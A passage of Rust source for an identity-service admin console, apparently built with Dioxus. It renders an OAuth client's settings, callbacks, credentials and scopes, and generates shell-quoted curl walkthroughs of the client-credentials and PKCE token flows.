        grant_client_credentials.set(found.grant_types.iter().any(|g| g == "client_credentials"));
        require_pkce.set(found.require_pkce);
        require_dpop.set(found.require_dpop);
    };

    rsx! {
        header { class: "console-hero",
            div {
                p { class: "m-0 mb-[0.55rem] text-accent-strong text-[0.7rem] font-extrabold tracking-widest uppercase", "OAuth Client" }
                h1 { class: "m-0 text-[clamp(1.45rem,2vw,2rem)] tracking-[-0.03em]", "{client.name}" }
                p { class: "max-w-208 mt-[0.35rem] text-text-muted leading-[1.5]", "{application_type_label(client.application_type)} · {lifecycle_label(client.status)}" }
            }
        }
        section { class: "rounded-lg border border-border bg-surface shadow-(--shadow)",
            div { class: "flex items-center justify-between gap-4 px-[1.1rem] py-4 border-b border-border", h2 { class: "m-0 text-[0.94rem]", "Effective configuration" } }
            div { class: "p-[1.1rem]",
                p { class: "text-text-muted text-[0.72rem] leading-[1.4]",
                    "{client_type_label(current().client_type)} · {auth_method_label(current().token_endpoint_auth_method)} · grants: {current().grant_types.join(\", \")} · PKCE {pkce_label(current().require_pkce)} · DPoP {dpop_label(current().require_dpop)}"
                }
                if can_manage {
                form { onsubmit: move |event| {
                        event.prevent_default();
                        form_error.set(None);
                        let mut grant_types = Vec::new();
                        if grant_auth_code() { grant_types.push("authorization_code".to_string()); }
                        if grant_refresh() { grant_types.push("refresh_token".to_string()); }
                        if grant_client_credentials() { grant_types.push("client_credentials".to_string()); }
                        let requested_client_type = if client_type_confidential() { OAuthClientType::Confidential } else { OAuthClientType::Public };
                        if requested_client_type == OAuthClientType::Public && active_credential_count > 0 {
                            form_error.set(Some(format!(
                                "Revoke the {active_credential_count} active credential(s) before making this application public.",
                            )));
                            return;
                        }
                        let input = UpdateOnboardingClient {
                            expected_revision: current().config_revision,
                            name: name().trim().to_owned(),
                            status: parse_lifecycle_code(&status_code().unwrap_or_default()),
                            application_type: parse_application_type_code(
                                &app_type_code().unwrap_or_default(),
                            ),
                            client_type: requested_client_type,
                            token_endpoint_auth_method: parse_auth_method_code(
                                &auth_method_code().unwrap_or_default(),
                            ),
                            grant_types,
                            require_pkce: require_pkce(),
                            require_dpop: require_dpop(),
                        };
                        let context = update_context.clone();
                        let client_id = update_client_id.clone();
                        spawn(async move {
                            let result = match context.tenant_id.clone() {
                                Some(tenant) => update_onboarding_client(tenant, context.realm_id.clone(), client_id.clone(), input).await,
                                None => update_standalone_onboarding_client(context.realm_id.clone(), client_id.clone(), input).await,
                            };
                            match result {
                                Ok(updated) => {
                                    hydrate_form(&updated);
                                    current.set(updated);
                                    on_refresh.call(());
                                }
                                Err(error) => {
                                    let message = crate::state::safe_error_message(&error);
                                    let is_conflict = message.contains("changed since it was read");
                                    if is_conflict {
                                        let fresh = match context.tenant_id.clone() {
                                            Some(tenant) => list_onboarding_clients(tenant, context.realm_id.clone()).await,
                                            None => list_standalone_onboarding_clients(context.realm_id.clone()).await,
                                        }
                                        .ok()
                                        .and_then(|clients| clients.into_iter().find(|found| found.id == client_id));
                                        if let Some(fresh) = fresh {
                                            hydrate_form(&fresh);
                                            current.set(fresh);
                                        }
                                        form_error.set(Some(format!(
                                            "{message} The current configuration below has been reloaded — review it and save again.",
                                        )));
                                    } else {
                                        form_error.set(Some(message));
                                    }
                                }
                            }
                        });
                    },
                    div { class: "grid grid-cols-1 sm:grid-cols-2 gap-4",
                        label { class: "grid content-start gap-[0.38rem]", span { "Name" } Input { required: true, value: name, oninput: move |event: FormEvent| name.set(event.value()) } }
                        label { class: "grid content-start gap-[0.38rem]", span { "Status" }
                            Select::<String> {
                                value: ReadSignal::new(status_code),
                                aria_label: "Status",
                                on_value_change: move |value: Option<String>| status_code.set(value),
                                SelectOption::<String> { index: 0usize, value: "active".to_string(), text_value: "Active".to_string(), "Active" }
                                SelectOption::<String> { index: 1usize, value: "disabled".to_string(), text_value: "Disabled".to_string(), "Disabled" }
                            }
                        }
                        label { class: "grid content-start gap-[0.38rem]", span { "Application type" }
                            Select::<String> {
                                value: ReadSignal::new(app_type_code),
                                aria_label: "Application type",
                                on_value_change: move |value: Option<String>| app_type_code.set(value),
                                SelectOption::<String> { index: 0usize, value: "native".to_string(), text_value: "Native app".to_string(), "Native app" }
                                SelectOption::<String> { index: 1usize, value: "single_page_web".to_string(), text_value: "Single-page web app".to_string(), "Single-page web app" }
                                SelectOption::<String> { index: 2usize, value: "regular_web".to_string(), text_value: "Regular web app".to_string(), "Regular web app" }
                                SelectOption::<String> { index: 3usize, value: "machine_to_machine".to_string(), text_value: "Machine-to-machine".to_string(), "Machine-to-machine" }
                            }
                        }
                        label { class: "grid content-start gap-[0.38rem]", span { "Token-endpoint authentication" }
                            Select::<String> {
                                value: ReadSignal::new(auth_method_code),
                                aria_label: "Token-endpoint authentication",
                                on_value_change: move |value: Option<String>| auth_method_code.set(value),
                                SelectOption::<String> { index: 0usize, value: "none".to_string(), text_value: "None (public client)".to_string(), "None (public client)" }
                                SelectOption::<String> { index: 1usize, value: "client_secret_basic".to_string(), text_value: "Client secret (Basic)".to_string(), "Client secret (Basic)" }
                                SelectOption::<String> { index: 2usize, value: "private_key_jwt".to_string(), text_value: "Private key JWT".to_string(), "Private key JWT" }
                            }
                        }
                        label { class: "field-inline", Checkbox { checked: client_type_confidential(), on_checked_change: move |value: bool| client_type_confidential.set(value) } span { "Confidential client" } }
                        label { class: "field-inline", Checkbox { checked: require_pkce(), on_checked_change: move |value: bool| require_pkce.set(value) } span { "Require S256 PKCE" } }
                        label { class: "field-inline", Checkbox { checked: require_dpop(), on_checked_change: move |value: bool| require_dpop.set(value) } span { "Require DPoP" } }
                        label { class: "field-inline", Checkbox { checked: grant_auth_code(), on_checked_change: move |value: bool| grant_auth_code.set(value) } span { "Authorization code" } }
                        label { class: "field-inline", Checkbox { checked: grant_refresh(), on_checked_change: move |value: bool| grant_refresh.set(value) } span { "Refresh token" } }
                        label { class: "field-inline", Checkbox { checked: grant_client_credentials(), on_checked_change: move |value: bool| grant_client_credentials.set(value) } span { "Client credentials" } }
                    }
                    if active_credential_count > 0 {
                        p { class: "text-text-muted text-[0.72rem] leading-[1.4]", "This application has {active_credential_count} active credential(s). Revoke them below before making it public." }
                    }
                    FormError { message: form_error() }
                    div { class: "flex justify-end gap-[0.65rem] mt-[1.2rem] pt-4 border-t border-border", Button { r#type: "submit", "Save changes" } }
                }
                }
            }
        }
        section { class: "rounded-lg border border-border bg-surface shadow-[var(--shadow)]", style: "margin-top: 1rem",
            div { class: "flex items-center justify-between gap-4 px-[1.1rem] py-4 border-b border-border", h2 { class: "m-0 text-[0.94rem]", "Callback URIs" } }
            div { class: "p-[1.1rem]",
                if current().callbacks.is_empty() {
                    p { "No callback URIs configured." }
                } else {
                    ul { class: "chip-list", for callback in current().callbacks.clone() {
                        li { key: "{callback.id}",
                            code { class: "font-mono text-[0.76rem]", "{callback.redirect_uri}" }
                            if can_manage {
                                Button {
                                    variant: ButtonVariant::Destructive,
                                    r#type: "button",
                                    onclick: {
                                        let context = remove_callback_context.clone();
                                        let client_id = remove_callback_client_id.clone();
                                        let redirect_uri_id = callback.id.clone();
                                        move |_| {
                                            let context = context.clone();
                                            let client_id = client_id.clone();
                                            let redirect_uri_id = redirect_uri_id.clone();
                                            callback_error.set(None);
                                            spawn(async move {
                                                let result = match context.tenant_id.clone() {
                                                    Some(tenant) => remove_onboarding_callback(tenant, context.realm_id.clone(), client_id, redirect_uri_id).await,
                                                    None => remove_standalone_onboarding_callback(context.realm_id.clone(), client_id, redirect_uri_id).await,
                                                };
                                                match result {
                                                    Ok(updated) => { hydrate_form(&updated); current.set(updated); on_refresh.call(()); }
                                                    Err(error) => callback_error.set(Some(crate::state::safe_error_message(&error))),
                                                }
                                            });
                                        }
                                    },
                                    "Remove"
                                }
                            }
                        }
                    } }
                }
                if can_manage && current().application_type != OAuthApplicationType::MachineToMachine {
                    form { onsubmit: move |event| {
                            event.prevent_default();
                            callback_error.set(None);
                            let uri = new_callback().trim().to_owned();
                            if uri.is_empty() {
                                callback_error.set(Some("Enter an exact callback URI.".to_string()));
                                return;
                            }
                            let context = callback_context.clone();
                            let client_id = callback_client_id.clone();
                            spawn(async move {
                                let result = match context.tenant_id.clone() {
                                    Some(tenant) => add_onboarding_callback(tenant, context.realm_id.clone(), client_id, AddOnboardingCallback { redirect_uri: uri }).await,
                                    None => add_standalone_onboarding_callback(context.realm_id.clone(), client_id, AddOnboardingCallback { redirect_uri: uri }).await,
                                };
                                match result {
                                    Ok(()) => { new_callback.set(String::new()); on_refresh.call(()); }
                                    Err(error) => callback_error.set(Some(crate::state::safe_error_message(&error))),
                                }
                            });
                        },
                        div { class: "grid grid-cols-1 sm:grid-cols-2 gap-4",
                            label { class: "grid content-start gap-[0.38rem]", span { "Add exact callback URI" } Input { class: "font-mono text-[0.76rem]", value: new_callback, oninput: move |event: FormEvent| new_callback.set(event.value()), placeholder: "https://app.example.com/callback" } }
                        }
                        FormError { message: callback_error() }
                        div { class: "flex justify-end gap-[0.65rem] mt-[1.2rem] pt-4 border-t border-border", Button { r#type: "submit", "Add callback" } }
                    }
                }
            }
        }
        if current().client_type == OAuthClientType::Confidential {
            section { class: "rounded-lg border border-border bg-surface shadow-[var(--shadow)]", style: "margin-top: 1rem",
                div { class: "flex items-center justify-between gap-4 px-[1.1rem] py-4 border-b border-border", h2 { class: "m-0 text-[0.94rem]", "Credentials" } }
                div { class: "p-[1.1rem]",
                    if creds().is_empty() {
                        p { "No credentials created yet." }
                    } else {
                        ul { class: "chip-list", for credential in creds() {
                            li { key: "{credential.id}",
                                code { class: "font-mono text-[0.76rem]", "{credential.id}" }
                                span { class: "text-text-muted text-[0.72rem] leading-[1.4]", " {credential.status}" }
                                if credential.revoked_at.is_none() && can_manage {
                                    Button {
                                        variant: ButtonVariant::Destructive,
                                        r#type: "button",
                                        onclick: {
                                            let context = revoke_credential_context.clone();
                                            let client_id = revoke_credential_client_id.clone();
                                            let credential_id = credential.id.clone();
                                            move |_| {
                                                let context = context.clone();
                                                let client_id = client_id.clone();
                                                let credential_id = credential_id.clone();
                                                credential_error.set(None);
                                                spawn(async move {
                                                    let result = match context.tenant_id.clone() {
                                                        Some(tenant) => revoke_onboarding_credential(tenant, context.realm_id.clone(), client_id, credential_id).await,
                                                        None => revoke_standalone_onboarding_credential(context.realm_id.clone(), client_id, credential_id).await,
                                                    };
                                                    match result {
                                                        Ok(revoked) => {
                                                            let mut updated = creds();
                                                            if let Some(entry) = updated.iter_mut().find(|entry| entry.id == revoked.id) { *entry = revoked; }
                                                            creds.set(updated);
                                                        }
                                                        Err(error) => credential_error.set(Some(crate::state::safe_error_message(&error))),
                                                    }
                                                });
                                            }
                                        },
                                        "Revoke"
                                    }
                                }
                            }
                        } }
                    }
                    if can_manage {
                        Button {
                            onclick: {
                                let context = credential_context.clone();
                                let client_id = credential_client_id.clone();
                                move |_| {
                                    let context = context.clone();
                                    let client_id = client_id.clone();
                                    credential_error.set(None);
                                    spawn(async move {
                                        let result = match context.tenant_id.clone() {
                                            Some(tenant) => create_onboarding_credential(tenant, context.realm_id.clone(), client_id, CreateOnboardingCredential { expires_at: None }).await,
                                            None => create_standalone_onboarding_credential(context.realm_id.clone(), client_id, CreateOnboardingCredential { expires_at: None }).await,
                                        };
                                        match result {
                                            Ok(value) => {
                                                created_secret.set(Some(value.secret.0));
                                                let mut updated = creds();
                                                updated.insert(0, crate::api::identity::OnboardingCredential { id: value.id, status: "active".to_string(), created_at: String::new(), expires_at: value.expires_at, revoked_at: None });
                                                creds.set(updated);
                                            }
                                            Err(error) => credential_error.set(Some(crate::state::safe_error_message(&error))),
                                        }
                                    });
                                }
                            },
                            "Create additional credential"
                        }
                    }
                    FormError { message: credential_error() }
                    if let Some(secret) = created_secret() { div { class: "notice", role: "status", p { "Copy this client secret now; it cannot be shown again." } code { class: "font-mono text-[0.76rem]", "{secret}" } } }
                }
            }
        }
        section { class: "rounded-lg border border-border bg-surface shadow-[var(--shadow)]", style: "margin-top: 1rem",
            div { class: "flex items-center justify-between gap-4 px-[1.1rem] py-4 border-b border-border", h2 { class: "m-0 text-[0.94rem]", "Allowed scopes" } }
            div { class: "p-[1.1rem]",
                if current().allowed_scopes.is_empty() {
                    p { "No scopes granted yet." }
                } else {
                    ul { class: "chip-list", for allowed in current().allowed_scopes.clone() {
                        li { key: "{allowed.scope_id}",
                            code { class: "font-mono text-[0.76rem]", "{allowed.name}" }
                            span { class: "text-text-muted text-[0.72rem] leading-[1.4]", " ({allowed.audience})" }
                            if can_manage {
                                Button {
                                    variant: ButtonVariant::Destructive,
                                    r#type: "button",
                                    onclick: {
                                        let context = revoke_scope_context.clone();
                                        let client_id = revoke_scope_client_id.clone();
                                        let scope_id = allowed.scope_id.clone();
                                        move |_| {
                                            let context = context.clone();
                                            let client_id = client_id.clone();
                                            let scope_id = scope_id.clone();
                                            scope_error.set(None);
                                            spawn(async move {
                                                let result = match context.tenant_id.clone() {
                                                    Some(tenant) => revoke_onboarding_scope(tenant, context.realm_id.clone(), client_id, scope_id).await,
                                                    None => revoke_standalone_onboarding_scope(context.realm_id.clone(), client_id, scope_id).await,
                                                };
                                                match result {
                                                    Ok(updated) => { current.set(updated); on_refresh.call(()); }
                                                    Err(error) => scope_error.set(Some(crate::state::safe_error_message(&error))),
                                                }
                                            });
                                        }
                                    },
                                    "Revoke"
                                }
                            }
                        }
                    } }
                }
                {
                    let allowed_ids: std::collections::HashSet<String> = current().allowed_scopes.iter().map(|allowed| allowed.scope_id.clone()).collect();
                    let grantable: Vec<_> = data.resource_scopes.iter().filter(|scope| !allowed_ids.contains(&scope.scope_id)).cloned().collect();
                    if can_manage && !grantable.is_empty() {
                        rsx! {
                            div { class: "grid grid-cols-1 sm:grid-cols-2 gap-4", style: "margin-top: .75rem",
                                label { class: "grid content-start gap-[0.38rem]",
                                    span { "Grant a scope" }
                                    Select::<String> {
                                        value: ReadSignal::new(grant_scope_id),
                                        placeholder: "Select a scope".to_string(),
                                        aria_label: "Grant a scope",
                                        on_value_change: move |value: Option<String>| grant_scope_id.set(value),
                                        for (index , scope) in grantable.clone().into_iter().enumerate() {
                                            SelectOption::<String> {
                                                key: "{scope.scope_id}",
                                                index,
                                                value: scope.scope_id.clone(),
                                                text_value: format!("{} ({})", scope.scope, scope.audience),
                                                "{scope.scope} ({scope.audience})"
                                            }
                                        }
                                    }
                                }
                            }
                            Button {
                                variant: ButtonVariant::Secondary,
                                r#type: "button",
                                onclick: {
                                    let context = grant_context.clone();
                                    let client_id = grant_client_id.clone();
                                    move |_| {
                                        let Some(scope_id) = grant_scope_id() else { return; };
                                        let context = context.clone();
                                        let client_id = client_id.clone();
                                        scope_error.set(None);
                                        spawn(async move {
                                            let result = match context.tenant_id.clone() {
                                                Some(tenant) => allow_onboarding_scope(tenant, context.realm_id.clone(), client_id, scope_id).await,
                                                None => allow_standalone_onboarding_scope(context.realm_id.clone(), client_id, scope_id).await,
                                            };
                                            match result {
                                                Ok(()) => { grant_scope_id.set(None); on_refresh.call(()); }
                                                Err(error) => scope_error.set(Some(crate::state::safe_error_message(&error))),
                                            }
                                        });
                                    }
                                },
                                "Grant"
                            }
                        }
                    } else {
                        rsx! {}
                    }
                }
                FormError { message: scope_error() }
            }
        }
        section { class: "rounded-lg border border-border bg-surface shadow-[var(--shadow)]", style: "margin-top: 1rem",
            div { class: "flex items-center justify-between gap-4 px-[1.1rem] py-4 border-b border-border", h2 { class: "m-0 text-[0.94rem]", "Run this flow" } }
            div { class: "p-[1.1rem]",
                if data.resource_scopes.is_empty() {
                    p { "Create a protected resource and scope to generate a runnable example." }
                } else {
                    div { class: "grid grid-cols-1 sm:grid-cols-2 gap-4",
                        label { class: "grid content-start gap-[0.38rem]",
                            span { "Resource scope" }
                            Select::<String> {
                                value: ReadSignal::new(flow_scope_id),
                                aria_label: "Resource scope",
                                on_value_change: move |value: Option<String>| flow_scope_id.set(value),
                                for (index , scope) in data.resource_scopes.clone().into_iter().enumerate() {
                                    SelectOption::<String> {
                                        key: "{scope.scope_id}",
                                        index,
                                        value: scope.scope_id.clone(),
                                        text_value: format!("{} ({})", scope.scope, scope.audience),
                                        "{scope.scope} ({scope.audience})"
                                    }
                                }
                            }
                        }
                    }
                    {
                        let selected = data.resource_scopes
                            .iter()
                            .find(|candidate| Some(candidate.scope_id.as_str()) == flow_scope_id().as_deref())
                            .or_else(|| data.resource_scopes.first());
                        let authorization_endpoint = endpoint_url(&data.endpoints, "authorization");
                        let token_endpoint = endpoint_url(&data.endpoints, "token");
                        let jwks_endpoint = endpoint_url(&data.endpoints, "jwks");
                        match selected {
                            None => rsx! {},
                            Some(scope) => {
                                let flow_snippet = if client.application_type == OAuthApplicationType::MachineToMachine {
                                    token_endpoint.clone().map(|token| machine_flow_snippet(&token, &client.id, &scope.scope))
                                } else {
                                    match (authorization_endpoint, token_endpoint, current().callbacks.first()) {
                                        (Some(auth), Some(token), Some(redirect)) => {
                                            Some(interactive_flow_snippet(&auth, &token, &client.id, &redirect.redirect_uri, &scope.scope))
                                        }
                                        _ => None,
                                    }
                                };
                                match flow_snippet {
                                    None => rsx! {
                                        p { "Add an exact callback URI and ensure the Realm's protocol endpoints are ready to generate a runnable example." }
                                    },
                                    Some(snippet) => {
                                        let resource_snippet = protected_resource_snippet(&data.realm.issuer, jwks_endpoint.as_deref(), &scope.audience, &scope.scope);
                                        rsx! {
                                            pre { class: "font-mono text-[0.76rem]", "{snippet}" }
                                            pre { class: "font-mono text-[0.76rem]", style: "margin-top: .5rem", "{resource_snippet}" }
                                            p { class: "text-text-muted text-[0.72rem] leading-[1.4]", "Every value shown is public Client, scope, or endpoint metadata. Codes, verifiers, secrets, and tokens are represented only as shell variable names your own shell fills in — never a literal value." }
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
    }
}

fn dpop_policy_code(policy: DpopPolicy) -> &'static str {
    match policy {
        DpopPolicy::Optional => "optional",
        DpopPolicy::RequiredForAgents => "required_for_agents",
        DpopPolicy::Required => "required",
    }
}

fn parse_dpop_policy(code: &str) -> DpopPolicy {
    match code {
        "required_for_agents" => DpopPolicy::RequiredForAgents,
        "required" => DpopPolicy::Required,
        _ => DpopPolicy::Optional,
    }
}

fn lifecycle_code(status: LifecycleStatus) -> &'static str {
    match status {
        LifecycleStatus::Active => "active",
        LifecycleStatus::Disabled => "disabled",
    }
}

fn parse_lifecycle_code(code: &str) -> LifecycleStatus {
    match code {
        "disabled" => LifecycleStatus::Disabled,
        _ => LifecycleStatus::Active,
    }
}

fn lifecycle_label(status: LifecycleStatus) -> &'static str {
    match status {
        LifecycleStatus::Active => "Active",
        LifecycleStatus::Disabled => "Disabled",
    }
}

fn application_type_code(kind: OAuthApplicationType) -> &'static str {
    match kind {
        OAuthApplicationType::Native => "native",
        OAuthApplicationType::SinglePageWeb => "single_page_web",
        OAuthApplicationType::RegularWeb => "regular_web",
        OAuthApplicationType::MachineToMachine => "machine_to_machine",
    }
}

fn parse_application_type_code(code: &str) -> OAuthApplicationType {
    match code {
        "native" => OAuthApplicationType::Native,
        "regular_web" => OAuthApplicationType::RegularWeb,
        "machine_to_machine" => OAuthApplicationType::MachineToMachine,
        _ => OAuthApplicationType::SinglePageWeb,
    }
}

fn application_type_label(kind: OAuthApplicationType) -> &'static str {
    match kind {
        OAuthApplicationType::Native => "Native app",
        OAuthApplicationType::SinglePageWeb => "Single-page web app",
        OAuthApplicationType::RegularWeb => "Regular web app",
        OAuthApplicationType::MachineToMachine => "Machine-to-machine",
    }
}

fn client_type_label(kind: OAuthClientType) -> &'static str {
    match kind {
        OAuthClientType::Public => "Public client",
        OAuthClientType::Confidential => "Confidential client",
    }
}

fn auth_method_code_str(method: shared::ClientAuthMethod) -> &'static str {
    match method {
        shared::ClientAuthMethod::None => "none",
        shared::ClientAuthMethod::ClientSecretBasic => "client_secret_basic",
        shared::ClientAuthMethod::PrivateKeyJwt => "private_key_jwt",
    }
}

fn parse_auth_method_code(code: &str) -> shared::ClientAuthMethod {
    match code {
        "client_secret_basic" => shared::ClientAuthMethod::ClientSecretBasic,
        "private_key_jwt" => shared::ClientAuthMethod::PrivateKeyJwt,
        _ => shared::ClientAuthMethod::None,
    }
}

fn auth_method_label(method: shared::ClientAuthMethod) -> &'static str {
    match method {
        shared::ClientAuthMethod::None => "no token-endpoint authentication",
        shared::ClientAuthMethod::ClientSecretBasic => "client secret (Basic)",
        shared::ClientAuthMethod::PrivateKeyJwt => "private key JWT",
    }
}

fn pkce_label(required: bool) -> &'static str {
    if required { "required" } else { "optional" }
}

fn dpop_label(required: bool) -> &'static str {
    if required { "required" } else { "optional" }
}

fn checklist_title(code: &str) -> &'static str {
    match code {
        "signing_key" => "Signing key",
        "resource_scope" => "Protected resource and scope",
        "client" => "OAuth application",
        "client_scope" => "Application scope access",
        "client_callback" => "Application callback URL",
        "test_user" => "Test Realm User",
        "interactive_ready" => "Interactive sign-in",
        "machine_ready" => "Machine-to-machine access",
        _ => "Setup requirement",
    }
}

fn checklist_state(state: RealmOnboardingState) -> &'static str {
    match state {
        RealmOnboardingState::Complete => "Ready",
        RealmOnboardingState::Incomplete => "Action needed",
        RealmOnboardingState::Blocked => "Permission required",
        RealmOnboardingState::NotApplicable => "Not required",
    }
}

/// The `data-state` value `.onboarding-checklist-status` keys its fixed (non-palette) colour off.
/// `NotApplicable` deliberately maps to no attribute, so it stays `--text-muted` rather than
/// claiming a colour for a requirement that does not apply to this Realm.
fn checklist_state_tone(state: RealmOnboardingState) -> &'static str {
    match state {
        RealmOnboardingState::Complete => "complete",
        RealmOnboardingState::Incomplete => "incomplete",
        RealmOnboardingState::Blocked => "blocked",
        RealmOnboardingState::NotApplicable => "",
    }
}

/// OAuth/OIDC endpoint identifiers as they appear in the protocol (RFC 8414, OIDC Discovery) are
/// lowercase machine names, not display text — rendering `endpoint.code` directly showed
/// "issuer", "jwks", "userinfo" etc. in lowercase throughout Connection Details.
fn endpoint_label(code: &str) -> &'static str {
    match code {
        "issuer" => "Issuer",
        "discovery" => "Discovery",
        "authorization" => "Authorization",
        "token" => "Token",
        "jwks" => "JWKS",
        "revocation" => "Revocation",
        "introspection" => "Introspection",
        "userinfo" => "UserInfo",
        _ => "Endpoint",
    }
}

fn test_user_delivery_status(delivery: RealmUserDeliveryStatus) -> &'static str {
    match delivery {
        RealmUserDeliveryStatus::Sent => "The activation link was sent.",
        RealmUserDeliveryStatus::Failed => {
            "The activation link was not delivered — resend it below."
        }
    }
}

fn checklist_action(action: &str) -> &'static str {
    match action {
        "keys" => "Create or activate a signing key",
        "resources" => "Create a protected resource and scope",
        "clients" => "Create or configure an OAuth application",
        "users" => "Provision or create a Realm User",
        _ => "Complete the required setup",
    }
}

fn endpoint_url(endpoints: &[RealmProtocolEndpoint], code: &str) -> Option<String> {
    endpoints
        .iter()
        .find(|endpoint| endpoint.code == code && endpoint.available)
        .and_then(|endpoint| endpoint.url.clone())
}

/// Wraps an administrator-supplied value (a Client ID, callback URI, scope, or audience) in
/// POSIX single quotes so pasting a generated snippet can never execute embedded shell syntax —
/// single quotes suppress every form of shell expansion except a literal `'`, which is escaped by
/// closing the quote, appending an escaped quote, and reopening it.
fn shell_quote(value: &str) -> String {
    format!("'{}'", value.replace('\'', "'\\''"))
}

/// Percent-encodes a value for direct inclusion in a URL query string literal. Unlike
/// [`shell_quote`], the encoded output is a strict subset of `[A-Za-z0-9-._~%+]`, so it never
/// introduces shell metacharacters, unbalanced quotes, or stray `&`/`=` delimiters either.
fn query_encode(value: &str) -> String {
    url::form_urlencoded::byte_serialize(value.as_bytes()).collect()
}

/// A fixed-template `client_credentials` walkthrough for the selected machine Client and scope.
/// Every administrator-supplied value is shell-quoted; the Client secret is always a placeholder
/// the administrator fills in from its one-time creation notice, and the response is parsed into
/// a shell variable name — `$ACCESS_TOKEN` — never a literal token value.
fn machine_flow_snippet(token_endpoint: &str, client_id: &str, scope: &str) -> String {
    format!(
        "export CLIENT_ID={client_id}\nexport CLIENT_SECRET={secret}\nexport SCOPE={scope}\nexport TOKEN_ENDPOINT={token_endpoint}\n\ncurl --fail --silent --show-error \\\n  --user \"$CLIENT_ID:$CLIENT_SECRET\" \\\n  --data-urlencode grant_type=client_credentials \\\n  --data-urlencode \"scope=$SCOPE\" \\\n  \"$TOKEN_ENDPOINT\" > /tmp/auth360-token.json\nexport ACCESS_TOKEN=$(jq -r .access_token /tmp/auth360-token.json)",
        client_id = shell_quote(client_id),
        secret = shell_quote("paste the one-time secret shown when you created this credential"),
        scope = shell_quote(scope),
        token_endpoint = shell_quote(token_endpoint),
    )
}

/// A fixed-template S256 PKCE authorization-code walkthrough for the selected interactive Client,
/// its exact callback URI, and scope. The verifier, challenge, state, authorization code, and
/// access token are all shell variables the administrator's own shell computes or fills in at run
/// time; none is ever a literal value this function — or the SSR/hydration output that calls it —
/// embeds.
fn interactive_flow_snippet(
    authorization_endpoint: &str,
    token_endpoint: &str,
    client_id: &str,
    redirect_uri: &str,
    scope: &str,
) -> String {
    let authorization_url = format!(
        "{}?response_type=code&client_id={}&redirect_uri={}&scope={}&code_challenge=$PKCE_CHALLENGE&code_challenge_method=S256&state=$STATE",
        authorization_endpoint.trim_end_matches('/'),
        query_encode(client_id),
        query_encode(redirect_uri),
        query_encode(scope),
    );
    format!(
        "export CLIENT_ID={client_id}\nexport REDIRECT_URI={redirect_uri}\nexport SCOPE={scope}\nexport TOKEN_ENDPOINT={token_endpoint}\nexport PKCE_VERIFIER=$(openssl rand -base64 96 | tr -d '=+/\\n' | cut -c1-64)\nexport PKCE_CHALLENGE=$(printf '%s' \"$PKCE_VERIFIER\" | openssl dgst -sha256 -binary | openssl base64 | tr -d '=' | tr '+/' '-_')\nexport STATE=$(openssl rand -hex 16)\n\n# Open this URL, sign in, and copy the \"code\" query parameter Auth360 redirects back with\necho \"{authorization_url}\"\n\nexport AUTHORIZATION_CODE=<paste the returned code>\ncurl --fail --silent --show-error \\\n  --data-urlencode grant_type=authorization_code \\\n  --data-urlencode \"code=$AUTHORIZATION_CODE\" \\\n  --data-urlencode \"code_verifier=$PKCE_VERIFIER\" \\\n  --data-urlencode \"redirect_uri=$REDIRECT_URI\" \\\n  \"$TOKEN_ENDPOINT\" > /tmp/auth360-token.json\nexport ACCESS_TOKEN=$(jq -r .access_token /tmp/auth360-token.json)",
        client_id = shell_quote(client_id),
        redirect_uri = shell_quote(redirect_uri),
        scope = shell_quote(scope),
        token_endpoint = shell_quote(token_endpoint),
        authorization_url = authorization_url,
    )
}

/// The Bearer call against `apps/examples/basic-example`'s `/hello/:name` route, using that
/// example's own environment variable names so the connection details it needs to validate this
/// Realm's tokens can be copied straight into its `.env`.
fn protected_resource_snippet(
    issuer: &str,
    jwks_endpoint: Option<&str>,
    audience: &str,
    scope: &str,
) -> String {
    format!(
        "# apps/examples/basic-example — copy these into its .env, then `cargo run -p auth360-hello-resource-server`\nexport AUTH360_ISSUER={issuer}\nexport AUTH360_JWKS_URL={jwks}\nexport AUTH360_AUDIENCE={audience}\nexport AUTH360_REQUIRED_SCOPE={scope}\n\ncurl --fail --silent --show-error \\\n  -H \"Authorization: Bearer $ACCESS_TOKEN\" \\\n  \"http://127.0.0.1:4010/hello/YourName\"",
        issuer = shell_quote(issuer),
        jwks = shell_quote(jwks_endpoint.unwrap_or_default()),
        audience = shell_quote(audience),
        scope = shell_quote(scope),
    )
}

#[component]
pub fn RealmListPage(context: RealmContext, #[props(default)] section: RealmSection) -> Element {
    let create_user_context = context.clone();
    let create_group_context = context.clone();
    // `context.realm_id` changes on a sidebar Realm switch while this component stays mounted —
    // see the comment on `RealmOnboardingPage`'s future.
    let mut users = use_server_future(use_reactive!(|context| async move {
        match context.tenant_id {
            Some(tenant_id) => list_realm_users(tenant_id, context.realm_id).await,
            None => list_standalone_realm_users(context.realm_id).await,
        }
    }))?;
    let mut groups = use_server_future(use_reactive!(|context| async move {
        match context.tenant_id {
            Some(tenant_id) => list_realm_groups(tenant_id, context.realm_id).await,
            None => list_standalone_realm_groups(context.realm_id).await,
        }
    }))?;
    let mut creating_user = use_signal(|| false);
    let mut creating_group = use_signal(|| false);
    let mut user_name = use_signal(String::new);
    let mut user_email = use_signal(String::new);
    let mut group_name = use_signal(String::new);
    let mut group_slug = use_signal(String::new);
    let mut group_slug_overridden = use_signal(|| false);
    let mut form_error = use_signal(|| None::<String>);
    let title = match section {
        RealmSection::Users => "Realm Users",
        RealmSection::Groups => "Realm Groups",
        RealmSection::Overview
        | RealmSection::Roles
        | RealmSection::Resources
        | RealmSection::Clients => "Realm overview",
    };
    let shows_users = section != RealmSection::Groups;
    let shows_groups = section != RealmSection::Users;
    let can_manage_users = crate::features::realm::can(&context, "user:write");
    let can_manage_groups = crate::features::realm::can(&context, "group:write");
    let user_link_tenant = context.tenant_id.clone();
    let user_link_realm = context.realm_id.clone();
    let group_link_tenant = context.tenant_id.clone();
    let group_link_realm = context.realm_id.clone();
    rsx! {
        header { class: "console-hero",
            div { p { class: "m-0 mb-[0.55rem] text-accent-strong text-[0.7rem] font-extrabold tracking-widest uppercase", "Realm Administration" } h1 { class: "m-0 tracking-[-0.03em]", "{title}" } p { class: "max-w-[52rem] mt-[0.35rem] leading-[1.5]", "Manage application identities, Groups, and access inside this isolated Realm. These identities are separate from Management Users." } }
            div { class: "page-actions",
                if shows_users && can_manage_users { Button { onclick: move |_| creating_user.set(!creating_user()), if creating_user() { "Cancel" } else { "Add Realm User" } } }
                if shows_groups && can_manage_groups { Button { onclick: move |_| creating_group.set(!creating_group()), if creating_group() { "Cancel" } else { "Create Group" } } }
            }
        }
        if shows_users && creating_user() {
